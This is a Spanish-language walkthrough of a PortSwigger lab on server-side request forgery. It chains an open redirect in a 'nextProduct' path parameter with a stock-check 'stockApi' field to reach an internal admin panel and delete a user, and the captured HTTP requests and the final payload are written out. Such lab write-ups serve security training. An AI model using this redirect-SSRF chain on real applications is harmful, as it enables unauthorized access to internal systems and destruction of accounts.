# Ejercicio:
Lab: SSRF with filter bypass via open redirection vulnerability

# Objetivo:
This lab has a stock check feature which fetches data from an internal system.

To solve the lab, change the stock check URL to access the admin interface at http://192.168.0.12:8080/admin and delete the user carlos.

The stock checker has been restricted to only access the local application, so you will need to find an open redirect affecting the application first.


# Herramientas
- Burpsuite

# Paso a paso
- En este ejercicio, como en los anteriores, debemos encontrar una vulnerabiliidad de Server-ide request forgery, pero esta vez con opne redirect.
Osea que se realice una petición a otro sistema, sobrepasando lo que se interponga.
- Primero, entramos al laboratorio, y elegimos un producto, para ver su stock y verlo en proxy de burp.
POST /product/stock HTTP/2
Host: 0ab800b404cf9a63835746b3009f0050.web-security-academy.net
Cookie: session=zCSyij16S19t2ey9q0g7U4A4ZzmYmwfK
Content-Length: 65
...
stockApi=%2Fproduct%2Fstock%2Fcheck%3FproductId%3D2%26storeId%3D1
Esto ya lo vi antes, pero me falta el "open redirect"
Entonces vamos a buscar alguna otra funcionalidad con algo por el estilo: return to listo o new product.
New product:
GET /product/nextProduct?currentProductId=2&path=/product?productId=3 HTTP/1.1
Host: 0ab800b404cf9a63835746b3009f0050.web-security-academy.net
Cookie: session=wGiL7QLNSG9tkMDuaAT4GyFrNRyy6yhZ; session=zCSyij16S19t2ey9q0g7U4A4ZzmYmwfK
Sec-Ch-Ua: "Chromium";v="151", "Not=A?Brand";v="99"

y podemos modificarlo por ejemplo así:

GET /product/nextProduct?currentProductId=2&path=http://192.168.0.12:8080/admin HTTP/2
Host: 0ab800b404cf9a63835746b3009f0050.web-security-academy.net
Cookie: session=wGiL7QLNSG9tkMDuaAT4GyFrNRyy6yhZ; session=zCSyij16S19t2ey9q0g7U4A4ZzmYmwfK
Sec-Ch-Ua: "Chromium";v="151", "Not=A?Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
----------------------------------------devuelve:
HTTP/2 302 Found
Location: http://192.168.0.12:8080/admin
X-Frame-Options: SAMEORIGIN
Content-Length: 0

- Acá nos enteramos que podemos redireccionar la aplicación, con esta vulnerabilidad.
Si volvemos al post a product/stock, podemos cambiar el stockApi por la ruta a donde queremos redigirnos.
- Ahora solo falta eliminar a Carlos:

stockApi=/product/nextProduct?currentProductId=1%26path=http://192.168.0.12:8080/admin/delete?username=carlos